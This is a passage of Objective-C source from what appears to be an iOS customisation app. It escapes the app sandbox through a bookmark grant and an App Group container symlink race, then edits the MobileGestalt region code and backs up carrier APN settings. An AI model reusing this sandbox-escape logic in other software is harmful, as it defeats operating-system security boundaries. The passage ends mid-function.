        MLog(lines, @"container manager symbols unavailable");
        return -1;
    }
    BOOL needRace = (os.majorVersion > 27) || (os.majorVersion == 27 && os.minorVersion >= 3);
    info[@"mode"] = needRace ? @"race" : @"legacy";
    NSArray<NSString *> *signedGroups = MGSignedAppGroups();
    NSMutableArray<NSString *> *groups = [NSMutableArray array];
    BOOL canRace = NO;
    if (needRace) {
        if (!MGTestParentWrite(lines)) {
            NSDictionary *grant = hd_photos_grant(kMGAppGroupParent);
            BOOL ok = [grant[@"ok"] boolValue];
            info[@"parentGrant"] = @(ok);
            MLog(lines, @"hotd0g parent grant ok=%d token=%@ path=%@ detail=%@", ok,
                 grant[@"tokenClass"] ?: @"-", grant[@"path"] ?: @"-", grant[@"detail"] ?: @"-");
        }
        canRace = MGTestParentWrite(lines);
        for (NSString *candidate in signedGroups) {
            if (![candidate hasPrefix:@"group."]) continue;
            if (!MGRepairContainerIfNeeded(candidate, lines) &&
                MGHasOrphanContainerCandidate(candidate)) {
                MLog(lines, @"container repair failed for %@; refusing to create an empty replacement", candidate);
                continue;
            }
            NSString *container = MGContainerPath(candidate);
            struct stat st;
            if (container.length &&
                ![container containsString:@"facet-apn-stage-"] &&
                lstat(container.fileSystemRepresentation, &st) == 0 && S_ISDIR(st.st_mode)) {
                [groups addObject:candidate];
            }
        }
    } else {
        groups = [MGUsableAppGroups() mutableCopy];
    }
    info[@"groups"] = groups;
    info[@"canRace"] = @(canRace);
    MLog(lines, @"unified cache: os=%@ mode=%@ groups=%@", info[@"os"], info[@"mode"],
         groups.count ? [groups componentsJoinedByString:@","] : @"-");
    if (!groups.count) {
        MLog(lines, @"no usable signed App Group (com.apple.security.application-groups is required on sandboxed builds)");
        return -1;
    }
    NSString *group = groups.firstObject;
    info[@"group"] = group;

    int64_t handle = -1;
    if (needRace && canRace) {
        for (NSString *candidate in groups) {
            handle = MGRaceTokenForGroup(candidate, lines, info);
            if (handle >= 0) break;
        }
    }
    if (handle < 0) {
        if (needRace) MLog(lines, @"race did not produce token; trying legacy symlink route");
        for (NSString *candidate in groups) {
            handle = MGLegacyTokenForGroup(candidate, lines, info);
            if (handle >= 0) break;
        }
    }
    if (handle < 0) {
        MLog(lines, @"MobileGestalt token acquisition failed");
        return -1;
    }
    BOOL writable = access(kMGCaches.fileSystemRepresentation, W_OK) == 0;
    info[@"cachesWritable"] = @(writable);
    MLog(lines, @"granted handle=%lld cachesWritable=%d", (long long)handle, writable);
    return handle;
}

static void MGRelease(int64_t handle) {
    if (handle >= 0 && gAPI.release) gAPI.release(handle);
}

static NSData * _Nullable MGReadAllFD(int fd) {
    off_t size = lseek(fd, 0, SEEK_END);
    if (size < 0 || lseek(fd, 0, SEEK_SET) < 0) return nil;
    NSMutableData *data = [NSMutableData dataWithLength:(NSUInteger)size];
    uint8_t *bytes = data.mutableBytes;
    size_t offset = 0;
    while (offset < (size_t)size) {
        ssize_t n = pread(fd, bytes + offset, (size_t)size - offset, (off_t)offset);
        if (n < 0) {
            if (errno == EINTR) continue;
            return nil;
        }
        if (n == 0) break;
        offset += (size_t)n;
    }
    data.length = offset;
    return data;
}

static BOOL MGPWriteAll(int fd, const void *buffer, size_t length) {
    const uint8_t *bytes = buffer;
    size_t offset = 0;
    while (offset < length) {
        ssize_t n = pwrite(fd, bytes + offset, length - offset, (off_t)offset);
        if (n < 0) {
            if (errno == EINTR) continue;
            return NO;
        }
        if (n == 0) return NO;
        offset += (size_t)n;
    }
    return YES;
}

static NSString *MGBackupPath(void) {
    NSString *documents = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *directory = [documents stringByAppendingPathComponent:@"Facet"];
    [NSFileManager.defaultManager createDirectoryAtPath:directory withIntermediateDirectories:YES attributes:nil error:nil];
    return [directory stringByAppendingPathComponent:@"MobileGestalt-original.plist"];
}

static NSDictionary *MGFinish(NSMutableArray<NSString *> *lines, NSMutableDictionary<NSString *, id> *info, BOOL ok) {
    info[@"lines"] = [lines copy];
    info[@"ok"] = @(ok);
    return [info copy];
}

NSDictionary *hd_cache_read_info(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSMutableDictionary<NSString *, id> *info = [NSMutableDictionary dictionary];
    int64_t handle = MAAcquireToken(lines, info);
    if (handle == -1) return MGFinish(lines, info, NO);
    errno = 0;
    NSData *data = [NSData dataWithContentsOfFile:kMGPlist];
    info[@"plistBytes"] = @(data.length ?: 0);
    MLog(lines, @"read MobileGestalt plist bytes=%lu errno=%d", (unsigned long)data.length, errno);
    if (data.length) {
        NSError *error = nil;
        id plist = [NSPropertyListSerialization propertyListWithData:data options:NSPropertyListImmutable format:NULL error:&error];
        if ([plist isKindOfClass:NSDictionary.class]) {
            NSDictionary *root = plist;
            NSDictionary *extra = [root[@"CacheExtra"] isKindOfClass:NSDictionary.class] ? root[@"CacheExtra"] : @{};
            info[@"cacheUUID"] = root[@"CacheUUID"] ?: @"";
            info[@"cacheExtraCount"] = @(extra.count);
            info[@"regionCode"] = extra[kMGRemoteKey] ?: @"";
            info[@"productType"] = extra[@"h9jDsbgj7xIVeIQ8S3/X3Q"] ?: @"";
            MLog(lines, @"CacheUUID=%@ CacheExtra=%lu region=%@ product=%@",
                 info[@"cacheUUID"], (unsigned long)extra.count, info[@"regionCode"], info[@"productType"]);
        } else {
            MLog(lines, @"plist parse failed: %@", error.localizedDescription ?: @"not a dictionary");
        }
    }
    info[@"backupPath"] = MGBackupPath();
    info[@"backupExists"] = @([NSFileManager.defaultManager fileExistsAtPath:(NSString *)info[@"backupPath"]]);
    MGRelease(handle);
    return MGFinish(lines, info, data.length > 0);
}

NSDictionary *hd_cache_rw_test(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSMutableDictionary<NSString *, id> *info = [NSMutableDictionary dictionary];
    int64_t handle = MAAcquireToken(lines, info);
    if (handle == -1) return MGFinish(lines, info, NO);
    errno = 0;
    int fd = open(kMGPlist.fileSystemRepresentation, O_RDWR);
    info[@"openRW"] = @(fd >= 0 ? 0 : errno);
    MLog(lines, @"open MobileGestalt plist O_RDWR fd=%d errno=%d", fd, errno);
    BOOL rwOK = NO;
    if (fd >= 0) {
        NSData *original = MGReadAllFD(fd);
        info[@"origLen"] = @(original.length ?: 0);
        if (original.length) {
            BOOL w1 = MGPWriteAll(fd, original.bytes, original.length);
            if (w1) fsync(fd);
            NSData *back1 = MGReadAllFD(fd);
            BOOL same = [back1 isEqualToData:original];
            NSMutableData *mutated = [original mutableCopy];
            ((uint8_t *)mutated.mutableBytes)[0] ^= 0x01;
            BOOL w2 = MGPWriteAll(fd, mutated.bytes, mutated.length);
            if (w2) fsync(fd);
            NSData *back2 = MGReadAllFD(fd);
            BOOL changed = back2.length == original.length && back2.length > 0 &&
                           memcmp(back2.bytes, original.bytes, original.length) != 0;
            BOOL w3 = MGPWriteAll(fd, original.bytes, original.length);
            if (w3) fsync(fd);
            NSData *back3 = MGReadAllFD(fd);
            BOOL restored = [back3 isEqualToData:original];
            info[@"writeSameOK"] = @(w1 && same);
            info[@"mutateOK"] = @(w2 && changed);
            info[@"restoreOK"] = @(w3 && restored);
            rwOK = (w1 && same && w2 && changed && w3 && restored);
            MLog(lines, @"rw writeSame=%d mutate=%d restore=%d", (w1 && same), (w2 && changed), (w3 && restored));
        }
        close(fd);
    }
    MGRelease(handle);
    return MGFinish(lines, info, rwOK);
}

NSDictionary *hd_cache_write_region(NSString *code) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSMutableDictionary<NSString *, id> *info = [NSMutableDictionary dictionary];
    if (![code isKindOfClass:NSString.class] || !code.length) {
        MLog(lines, @"region code is empty");
        return MGFinish(lines, info, NO);
    }
    int64_t handle = MAAcquireToken(lines, info);
    if (handle == -1) return MGFinish(lines, info, NO);
    NSData *original = [NSData dataWithContentsOfFile:kMGPlist];
    if (!original.length) {
        MLog(lines, @"cannot read MobileGestalt plist");
        MGRelease(handle);
        return MGFinish(lines, info, NO);
    }
    NSString *backupPath = MGBackupPath();
    info[@"backupPath"] = backupPath;
    if (![NSFileManager.defaultManager fileExistsAtPath:backupPath]) {
        BOOL saved = [original writeToFile:backupPath options:NSDataWritingAtomic error:nil];
        MLog(lines, @"backup original (%lu bytes) -> %@ ok=%d", (unsigned long)original.length, backupPath, saved);
    }
    NSError *error = nil;
    id plist = [NSPropertyListSerialization propertyListWithData:original options:NSPropertyListMutableContainersAndLeaves format:NULL error:&error];
    if (![plist isKindOfClass:NSDictionary.class] ||
        ![((NSDictionary *)plist)[@"CacheExtra"] isKindOfClass:NSDictionary.class]) {
        MLog(lines, @"MobileGestalt plist has no CacheExtra dictionary: %@", error.localizedDescription ?: @"");
        MGRelease(handle);
        return MGFinish(lines, info, NO);
    }
    NSMutableDictionary *root = [plist mutableCopy];
    NSMutableDictionary *extra = [root[@"CacheExtra"] mutableCopy];
    extra[kMGRemoteKey] = code;
    root[@"CacheExtra"] = extra;
    NSData *updated = [NSPropertyListSerialization dataWithPropertyList:root
                                                                 format:NSPropertyListBinaryFormat_v1_0
                                                                options:0 error:&error];
    if (!updated.length) {
        MLog(lines, @"plist encode failed: %@", error.localizedDescription ?: @"");
        MGRelease(handle);
        return MGFinish(lines, info, NO);
    }
    errno = 0;
    int fd = open(kMGPlist.fileSystemRepresentation, O_WRONLY | O_TRUNC);
    int openError = errno;
    MLog(lines, @"open MobileGestalt plist O_WRONLY|O_TRUNC fd=%d errno=%d", fd, openError);
    BOOL wrote = NO;
    if (fd >= 0) {
        wrote = MGPWriteAll(fd, updated.bytes, updated.length);
        if (wrote) fsync(fd);
        close(fd);
    }
    BOOL verified = NO;
    if (wrote) {
        NSData *readback = [NSData dataWithContentsOfFile:kMGPlist];
        id check = readback.length ? [NSPropertyListSerialization propertyListWithData:readback options:NSPropertyListImmutable format:NULL error:nil] : nil;
        NSString *value = [check isKindOfClass:NSDictionary.class] &&
                          [((NSDictionary *)check)[@"CacheExtra"] isKindOfClass:NSDictionary.class]
                              ? ((NSDictionary *)check)[@"CacheExtra"][kMGRemoteKey] : nil;
        verified = [value isEqualToString:code];
        MLog(lines, @"write %lu bytes, readback region=%@ verified=%d", (unsigned long)updated.length, value ?: @"-", verified);
    }
    if (!verified) {
        MLog(lines, @"write failed; restoring original bytes");
        int restoreFD = open(kMGPlist.fileSystemRepresentation, O_WRONLY | O_TRUNC);
        if (restoreFD >= 0) {
            MGPWriteAll(restoreFD, original.bytes, original.length);
            fsync(restoreFD);
            close(restoreFD);
        }
        MGRelease(handle);
        return MGFinish(lines, info, NO);
    }
    info[@"regionCode"] = code;
    MGRelease(handle);
    return MGFinish(lines, info, YES);
}

NSDictionary *hd_cache_restore_backup(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSMutableDictionary<NSString *, id> *info = [NSMutableDictionary dictionary];
    NSString *backupPath = MGBackupPath();
    info[@"backupPath"] = backupPath;
    NSData *original = [NSData dataWithContentsOfFile:backupPath];
    if (!original.length) {
        MLog(lines, @"no backup at %@", backupPath);
        return MGFinish(lines, info, NO);
    }
    int64_t handle = MAAcquireToken(lines, info);
    if (handle == -1) return MGFinish(lines, info, NO);
    errno = 0;
    int fd = open(kMGPlist.fileSystemRepresentation, O_WRONLY | O_TRUNC);
    int openError = errno;
    MLog(lines, @"restore backup (%lu bytes) open fd=%d errno=%d", (unsigned long)original.length, fd, openError);
    BOOL wrote = NO;
    if (fd >= 0) {
        wrote = MGPWriteAll(fd, original.bytes, original.length);
        if (wrote) fsync(fd);
        close(fd);
    }
    NSData *readback = [NSData dataWithContentsOfFile:kMGPlist];
    BOOL verified = wrote && [readback isEqualToData:original];
    MLog(lines, @"restore readback verified=%d", verified);
    MGRelease(handle);
    return MGFinish(lines, info, verified);
}

#pragma mark - SIM APN / CommCenter preferences

static BOOL APNValidName(NSString *name) {
    if (![name isKindOfClass:NSString.class] || !name.length) return NO;
    if ([name isEqualToString:@"."] || [name isEqualToString:@".."]) return NO;
    if ([name containsString:@"/"]) return NO;
    return YES;
}

static NSData * _Nullable APNReadFile(NSString *path, int *outErr) {
    const char *p = path.fileSystemRepresentation;
    int fd = p ? open(p, O_RDONLY) : -1;
    if (fd < 0) {
        if (outErr) *outErr = p ? errno : EINVAL;
        return nil;
    }
    NSData *data = MGReadAllFD(fd);
    int e = errno;
    close(fd);
    if (!data && outErr) *outErr = e;
    return data;
}

/// Writes a sibling temporary file and renames it over the target. The target
/// is never unlinked before the replacement is complete, and the readback is
/// verified. This is used only for restoring APN backups.
static BOOL APNWriteFileAtomic(NSString *path, NSData *data, mode_t mode, int *outErr) {
    NSString *directory = [path stringByDeletingLastPathComponent];
    NSString *temporary = [directory stringByAppendingPathComponent:
                           [NSString stringWithFormat:@".facet-restore-%d-%u",
                            getpid(), (unsigned)arc4random()]];
    const char *p = temporary.fileSystemRepresentation;
    int fd = p ? open(p, O_CREAT | O_EXCL | O_WRONLY, mode) : -1;
    if (fd < 0) {
        if (outErr) *outErr = p ? errno : EINVAL;
        return NO;
    }
    BOOL ok = MGPWriteAll(fd, data.bytes, data.length);
    if (ok && fchmod(fd, mode) != 0) ok = NO;
    if (ok && fsync(fd) != 0) ok = NO;
    int e = errno;
    if (close(fd) != 0 && ok) {
        ok = NO;
        e = errno;
    }
    if (!ok) {
        unlink(p);
        if (outErr) *outErr = e;
        return NO;
    }
    errno = 0;
    if (rename(p, path.fileSystemRepresentation) != 0) {
        int renameError = errno;
        unlink(p);
        if (outErr) *outErr = renameError;
        return NO;
    }
    int dfd = open(directory.fileSystemRepresentation, O_RDONLY);
    if (dfd >= 0) {
        fsync(dfd);
        close(dfd);
    }
    int readError = 0;
    NSData *readback = APNReadFile(path, &readError);
    if (![readback isEqualToData:data]) {
        if (outErr) *outErr = readError ? readError : EIO;
        return NO;
    }
    return YES;
}

static NSArray<NSString *> *APNPlistAPNKeys(NSDictionary *plist) {
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    for (id key in plist) {
        if (![key isKindOfClass:NSString.class]) continue;
        NSString *lower = [(NSString *)key lowercaseString];
        if ([lower containsString:@"apn"] ||
            [lower containsString:@"carrier"] ||
            [lower containsString:@"mms"] ||
            [lower containsString:@"internet"]) {
            [out addObject:key];
        }
    }
    return [out sortedArrayUsingSelector:@selector(compare:)];
}

/// Tries the direct hotd0g bookmark grant first, then the iOS 27.3+ App Group
/// race through a staging directory. The staging directory is kept only when
/// the issued token path points at it; otherwise it is removed immediately.
static int64_t MAAcquireAPNToken(NSMutableArray<NSString *> *lines,
                                 NSMutableDictionary<NSString *, id> *info,
                                 BOOL needsWrite) {
    info[@"route"] = @"none";
    info[@"needsWrite"] = @(needsWrite);
    NSOperatingSystemVersion os = NSProcessInfo.processInfo.operatingSystemVersion;
    info[@"os"] = [NSString stringWithFormat:@"%ld.%ld.%ld",
                   (long)os.majorVersion, (long)os.minorVersion, (long)os.patchVersion];
    MLog(lines, @"APN access: os=%@", info[@"os"]);
    if (MGIsDirect()) {
        info[@"route"] = @"direct";
        info[@"direct"] = @YES;
        info[@"dirWritable"] = @(access(kAPNPrefs.fileSystemRepresentation, W_OK) == 0);
        MLog(lines, @"APN access: os=%@ mode=direct (no-sandbox)", info[@"os"]);
        return kMGDirectHandle;
    }
    BOOL apiLoaded = MGLoadAPI();

    // 1. Plain bookmark. This is enough on older iOS versions and, on some
    //    builds, may already cover /private/var/wireless.
    NSDictionary *direct = hd_grant_path(kAPNPrefs);
    info[@"directGrantStage"] = direct[@"stage"] ?: @"";
    info[@"directGrantDetail"] = direct[@"detail"] ?: @"";
    BOOL readable = access(kAPNPrefs.fileSystemRepresentation, R_OK) == 0;
    BOOL writable = access(kAPNPrefs.fileSystemRepresentation, W_OK) == 0;
    if ([direct[@"ok"] boolValue] && readable && (!needsWrite || writable)) {
        info[@"route"] = @"bookmark";
        info[@"tokenPath"] = direct[@"path"] ?: kAPNPrefs;
        NSNumber *h = direct[@"handle"];
        MLog(lines, @"bookmark grant covers %@", info[@"tokenPath"]);
        return h ? h.longLongValue : -2;
    }
    if ([direct[@"ok"] boolValue]) {
        MLog(lines, @"bookmark grant succeeded but target is not %@ (errno=%d)",
             needsWrite ? @"writable" : @"readable", errno);
        NSNumber *h = direct[@"handle"];
        if (h) {
            if (gAPI.release) {
                gAPI.release(h.longLongValue);
            } else {
                int64_t (*releaseScope)(int64_t) = dlsym(RTLD_DEFAULT, "sandbox_extension_release");
                if (releaseScope) releaseScope(h.longLongValue);
            }
        }
    } else {
        MLog(lines, @"bookmark grant failed stage=%@ detail=%@",
             direct[@"stage"] ?: @"?", direct[@"detail"] ?: @"?");
    }
    if (!apiLoaded) {
        MLog(lines, @"container manager symbols unavailable for the App Group race");
        return -1;
    }

    // 2. iOS 27.3+ App Group race. We need a signed App Group and write access
    //    to the App Group parent to swap the container root.
    NSArray<NSString *> *signedGroups = MGSignedAppGroups();
    if (!signedGroups.count) {
        MLog(lines, @"no usable signed App Group (sign with com.apple.security.application-groups)");
        return -1;
    }
    if (!MGTestParentWrite(lines)) {
        NSDictionary *grant = hd_photos_grant(kMGAppGroupParent);
        info[@"parentGrant"] = @([grant[@"ok"] boolValue]);
        MLog(lines, @"hotd0g parent grant ok=%@ stage=%@ detail=%@",
             grant[@"ok"] ?: @NO, grant[@"stage"] ?: @"?", grant[@"detail"] ?: @"?");
    }
    if (!MGTestParentWrite(lines)) {
        MLog(lines, @"App Group parent is not writable; cannot run the container race");
        return -1;
    }

    // Repair an interrupted race before removing staging directories, then
    // filter to groups whose container root is a real directory. Only when no
    // orphan candidate exists do we allow the creating containerURL fallback
    // (normal first run).
    NSMutableArray<NSString *> *groups = [NSMutableArray array];
    for (NSString *group in signedGroups) {
        if (![group hasPrefix:@"group."]) continue;
        if (!MGRepairContainerIfNeeded(group, lines) &&
            MGHasOrphanContainerCandidate(group)) {
            MLog(lines, @"container repair failed for %@; refusing to create an empty replacement", group);
            continue;
        }
        NSString *container = MGContainerPath(group);
        struct stat st;
        if (container.length &&
            ![container containsString:@"facet-apn-stage-"] &&
            lstat(container.fileSystemRepresentation, &st) == 0 && S_ISDIR(st.st_mode)) {
            [groups addObject:group];
        }
    }
    info[@"groups"] = groups;
    if (!groups.count) {
        MLog(lines, @"no usable signed App Group with a real container root");
        return -1;
    }

    // Remove staging directories left by earlier attempts. Operations are
    // serialized by the Swift store, so no earlier token is still active.
    NSString *tmp = NSTemporaryDirectory();
    if (MGStagingContainerSymlinkPaths().count > 0) {
        MLog(lines, @"skipping stale staging cleanup: a container root still points at staging");
    } else {
        NSArray<NSString *> *stale = [NSFileManager.defaultManager contentsOfDirectoryAtPath:tmp error:nil];
        for (NSString *item in stale) {
            if ([item hasPrefix:@"facet-apn-stage-"]) {
                [NSFileManager.defaultManager removeItemAtPath:[tmp stringByAppendingPathComponent:item] error:nil];
            }
        }
    }

    NSString *staging = [tmp stringByAppendingPathComponent:
                         [NSString stringWithFormat:@"facet-apn-stage-%d-%u",
                          getpid(), (unsigned)arc4random()]];
    NSFileManager *fm = NSFileManager.defaultManager;
    NSError *error = nil;
    if (![fm createDirectoryAtPath:staging withIntermediateDirectories:YES attributes:nil error:&error]) {
        MLog(lines, @"staging create failed: %@", error.localizedDescription ?: @"?");
        return -1;
    }
    NSString *library = [staging stringByAppendingPathComponent:@"Library"];
    if (![fm createDirectoryAtPath:library withIntermediateDirectories:YES attributes:nil error:&error]) {
        MLog(lines, @"staging Library create failed: %@", error.localizedDescription ?: @"?");
        [fm removeItemAtPath:staging error:nil];
        return -1;
    }
    NSString *caches = [library stringByAppendingPathComponent:@"Caches"];
    unlink(caches.fileSystemRepresentation);
    if (symlink(kAPNPrefs.fileSystemRepresentation, caches.fileSystemRepresentation) != 0) {
        MLog(lines, @"staging Caches symlink failed errno=%d", errno);
        [fm removeItemAtPath:staging error:nil];
        return -1;
    }
    info[@"staging"] = staging;

    for (NSString *group in groups) {
        info[@"appGroup"] = group;
        int64_t handle = MGRaceTokenForTarget(group, staging, kAPNPrefs, lines, info);
        if (handle != -1) {
            info[@"route"] = @"race";
            NSString *tokenPath = info[@"tokenPath"];
            if (tokenPath.length && ![tokenPath hasPrefix:staging]) {
                [fm removeItemAtPath:staging error:nil];
            }
            MLog(lines, @"APN race granted handle=%lld route=%@", (long long)handle, info[@"route"]);
            return handle;
        }
    }
    [fm removeItemAtPath:staging error:nil];
    MLog(lines, @"APN token acquisition failed");
    return -1;
}

static NSString *APNModeString(mode_t m) {
    char s[11];
    switch (m & S_IFMT) {
        case S_IFDIR:  s[0] = 'd'; break;
        case S_IFLNK:  s[0] = 'l'; break;
        case S_IFREG:  s[0] = '-'; break;
        case S_IFSOCK: s[0] = 's'; break;
        case S_IFIFO:  s[0] = 'p'; break;
        case S_IFCHR:  s[0] = 'c'; break;
        case S_IFBLK:  s[0] = 'b'; break;
        default:       s[0] = '?'; break;
    }
    const char *rwx = "rwxrwxrwx";
    for (int i = 0; i < 9; i++) s[i + 1] = (m & (1 << (8 - i))) ? rwx[i] : '-';
    if (m & S_ISUID) s[3] = (m & S_IXUSR) ? 's' : 'S';
    if (m & S_ISGID) s[6] = (m & S_IXGRP) ? 's' : 'S';
    if (m & S_ISVTX) s[9] = (m & S_IXOTH) ? 't' : 'T';
    s[10] = 0;
    return @(s);
}

static NSDictionary *APNStatus(NSString *path) {
    struct stat st;
    BOOL exists = (lstat(path.fileSystemRepresentation, &st) == 0);
    int le = exists ? 0 : errno;
    BOOL isDir = NO;
    if (exists) {
        isDir = S_ISDIR(st.st_mode);
        if (S_ISLNK(st.st_mode)) {
            struct stat ts;
            if (stat(path.fileSystemRepresentation, &ts) == 0) isDir = S_ISDIR(ts.st_mode);
        }
    }
    BOOL readable = (access(path.fileSystemRepresentation, R_OK) == 0);
    BOOL writable = (access(path.fileSystemRepresentation, W_OK) == 0);
    return @{
        @"exists": @(exists),
        @"errnoValue": @(le),
        @"isDir": @(isDir),
        @"readable": @(readable),
        @"writable": @(writable),
        @"size": @(exists ? (unsigned long long)st.st_size : 0),
        @"modeString": exists ? APNModeString(st.st_mode) : @"?????????",
        @"uid": @(exists ? st.st_uid : 0),
        @"gid": @(exists ? st.st_gid : 0),
        @"mtime": @(exists ? (double)st.st_mtimespec.tv_sec : 0),
        @"isLink": @(exists && S_ISLNK(st.st_mode)),
        @"isRegular": @(exists && S_ISREG(st.st_mode)),
    };
}

static NSDictionary *APNList(NSString *path) {
    DIR *dir = opendir(path.fileSystemRepresentation);
    if (!dir) {
        return @{ @"ok": @NO, @"errnoValue": @(errno), @"entries": @[] };
    }
    NSMutableArray<NSDictionary *> *out = [NSMutableArray array];
    struct dirent *entry;
    while ((entry = readdir(dir))) {
        if (!strcmp(entry->d_name, ".") || !strcmp(entry->d_name, "..")) continue;
        NSString *name = @(entry->d_name);
        if (!name) continue;
        NSString *full = [path stringByAppendingPathComponent:name];
        NSMutableDictionary *item = [APNStatus(full) mutableCopy];
        item[@"name"] = name;
        item[@"path"] = full;
        [out addObject:[item copy]];
    }
    closedir(dir);
    [out sortUsingComparator:^NSComparisonResult(NSDictionary *a, NSDictionary *b) {
        return [a[@"name"] localizedStandardCompare:b[@"name"]];
    }];
    return @{ @"ok": @YES, @"entries": [out copy] };
}

static NSDictionary *APNFileInfo(NSString *name) {
    NSString *path = [kAPNPrefs stringByAppendingPathComponent:name];
    NSDictionary *status = APNStatus(path);
    NSMutableDictionary *entry = [NSMutableDictionary dictionary];
    entry[@"name"] = name;
    entry[@"path"] = path;
    entry[@"exists"] = status[@"exists"] ?: @NO;
    entry[@"size"] = status[@"size"] ?: @0;
    entry[@"modeString"] = status[@"modeString"] ?: @"";
    entry[@"uid"] = status[@"uid"] ?: @0;
    entry[@"gid"] = status[@"gid"] ?: @0;
    entry[@"readable"] = status[@"readable"] ?: @NO;
    entry[@"writable"] = status[@"writable"] ?: @NO;

    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) == 0) {
        entry[@"mode"] = @(st.st_mode);
        entry[@"isLink"] = @(S_ISLNK(st.st_mode));
        entry[@"isRegular"] = @(S_ISREG(st.st_mode));
    }

    if ([status[@"exists"] boolValue]) {
        int e = 0;
        NSData *data = APNReadFile(path, &e);
        if (data) {
            entry[@"readableBytes"] = @(data.length);
            id plist = [NSPropertyListSerialization propertyListWithData:data
                                                                 options:NSPropertyListImmutable
                                                                   format:NULL
                                                                    error:nil];
            if ([plist isKindOfClass:NSDictionary.class]) {
                NSDictionary *dict = plist;
                NSArray *keys = [dict.allKeys sortedArrayUsingSelector:@selector(compare:)];
                NSMutableArray<NSString *> *stringKeys = [NSMutableArray array];
                for (id key in keys) {
                    if ([key isKindOfClass:NSString.class]) [stringKeys addObject:key];
                }
                entry[@"plistKeys"] = stringKeys;
                entry[@"plistAPNKeys"] = APNPlistAPNKeys(dict);
            }
        } else {
            entry[@"readErrno"] = @(e);
        }
    }
    return entry;
}

NSDictionary *hd_apn_probe(void) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSMutableDictionary<NSString *, id> *info = [NSMutableDictionary dictionary];
    int64_t handle = MAAcquireAPNToken(lines, info, NO);
    BOOL acquired = (handle != -1);

    NSDictionary *dirStatus = APNStatus(kAPNPrefs);
    info[@"dirStatus"] = dirStatus;
    info[@"dirReadable"] = @([dirStatus[@"readable"] boolValue]);
    info[@"dirWritable"] = @([dirStatus[@"writable"] boolValue]);
    NSDictionary *listing = APNList(kAPNPrefs);
    NSArray *entries = listing[@"entries"] ?: @[];
    info[@"entries"] = entries;

    NSMutableArray<NSString *> *apnNames = [NSMutableArray arrayWithArray:@[
        @"com.apple.commcenter.attach_apn.plist",
        @"com.apple.commcenter.omadm_apns.plist",
        @"com.apple.commcenter.device_specific_nobackup.plist",
        @"com.apple.commcenter.carrier_bundle.plist",
        @"com.apple.commcenter.plist",
        @"com.apple.commcenter.data.plist",
        @"com.apple.telephony.overrides.plist",
    ]];
    for (NSDictionary *entry in entries) {
        NSString *name = entry[@"name"];
        if ([name isKindOfClass:NSString.class] &&
            ![name hasPrefix:@".facet-"] &&
            [name.lowercaseString containsString:@"apn"]) {
            [apnNames addObject:name];
        }
    }
    NSArray<NSString *> *sortedNames = [[[NSSet setWithArray:apnNames] allObjects]
                                        sortedArrayUsingSelector:@selector(compare:)];
    info[@"apnNames"] = sortedNames;
    NSMutableArray<NSDictionary *> *apnFiles = [NSMutableArray array];
    for (NSString *name in sortedNames) {
        [apnFiles addObject:APNFileInfo(name)];
    }
    info[@"apnFiles"] = apnFiles;

    if (acquired && [dirStatus[@"writable"] boolValue]) {
        NSString *probe = [kAPNPrefs stringByAppendingPathComponent:
                           [NSString stringWithFormat:@".facet-apn-probe-%d-%u",
                            getpid(), (unsigned)arc4random()]];
        errno = 0;
        int fd = open(probe.fileSystemRepresentation, O_CREAT | O_EXCL | O_WRONLY, 0600);
        int e = errno;
        if (fd >= 0) {
            close(fd);
            unlink(probe.fileSystemRepresentation);
            info[@"createProbe"] = @YES;
            MLog(lines, @"directory create probe succeeded");
        } else {
            info[@"createProbe"] = @NO;
            info[@"createProbeErrno"] = @(e);
            MLog(lines, @"directory create probe failed errno=%d", e);
        }
    } else {
        info[@"createProbe"] = @NO;
    }

    if (handle >= 0) MGRelease(handle);
    BOOL ok = acquired || [dirStatus[@"readable"] boolValue];
    return MGFinish(lines, info, ok);
}

static NSDictionary *APNReadManifest(NSString *backupDirectory) {
    if (!backupDirectory.length) return nil;
    NSData *data = [NSData dataWithContentsOfFile:
                    [backupDirectory stringByAppendingPathComponent:@"manifest.plist"]];
    if (!data.length) return nil;
    id plist = [NSPropertyListSerialization propertyListWithData:data
                                                         options:NSPropertyListImmutable
                                                           format:NULL
                                                            error:nil];
    return [plist isKindOfClass:NSDictionary.class] ? plist : nil;
}

NSDictionary *hd_apn_backup(NSArray<NSString *> *names) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSMutableDictionary<NSString *, id> *info = [NSMutableDictionary dictionary];
    if (!names.count) {
        MLog(lines, @"no files selected");
        return MGFinish(lines, info, NO);
    }
    int64_t handle = MAAcquireAPNToken(lines, info, NO);
    if (handle == -1) return MGFinish(lines, info, NO);

    NSString *documents = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *stamp = [NSString stringWithFormat:@"%.0f-%u",
                       [[NSDate date] timeIntervalSince1970] * 1000.0,
                       (unsigned)arc4random()];
    NSString *dir = [documents stringByAppendingPathComponent:
                     [NSString stringWithFormat:@"Facet/APN-backup-%@", stamp]];
    NSFileManager *fm = NSFileManager.defaultManager;
    NSError *error = nil;
    if (![fm createDirectoryAtPath:dir withIntermediateDirectories:YES attributes:nil error:&error]) {
        MLog(lines, @"backup directory create failed: %@", error.localizedDescription ?: @"?");
        if (handle >= 0) MGRelease(handle);
        return MGFinish(lines, info, NO);
    }

    NSMutableArray<NSString *> *saved = [NSMutableArray array];
    NSMutableDictionary *manifest = [NSMutableDictionary dictionary];
    manifest[@"_created"] = [NSDate date].description ?: @"";
    for (NSString *name in names) {
        if (!APNValidName(name)) {
            MLog(lines, @"invalid file name: %@", name ?: @"(null)");
            continue;
        }
        NSString *path = [kAPNPrefs stringByAppendingPathComponent:name];
        struct stat st;
        if (lstat(path.fileSystemRepresentation, &st) != 0) {
            MLog(lines, @"%@: lstat failed errno=%d", name, errno);
            continue;
        }
        if (S_ISLNK(st.st_mode)) {
            struct stat target;
            if (stat(path.fileSystemRepresentation, &target) != 0) {
                MLog(lines, @"%@: symlink target unavailable errno=%d", name, errno);
                continue;
            }
            st = target;
        }
        int e = 0;
        NSData *data = APNReadFile(path, &e);
        if (!data) {
            MLog(lines, @"%@: read failed errno=%d", name, e);
            continue;
        }
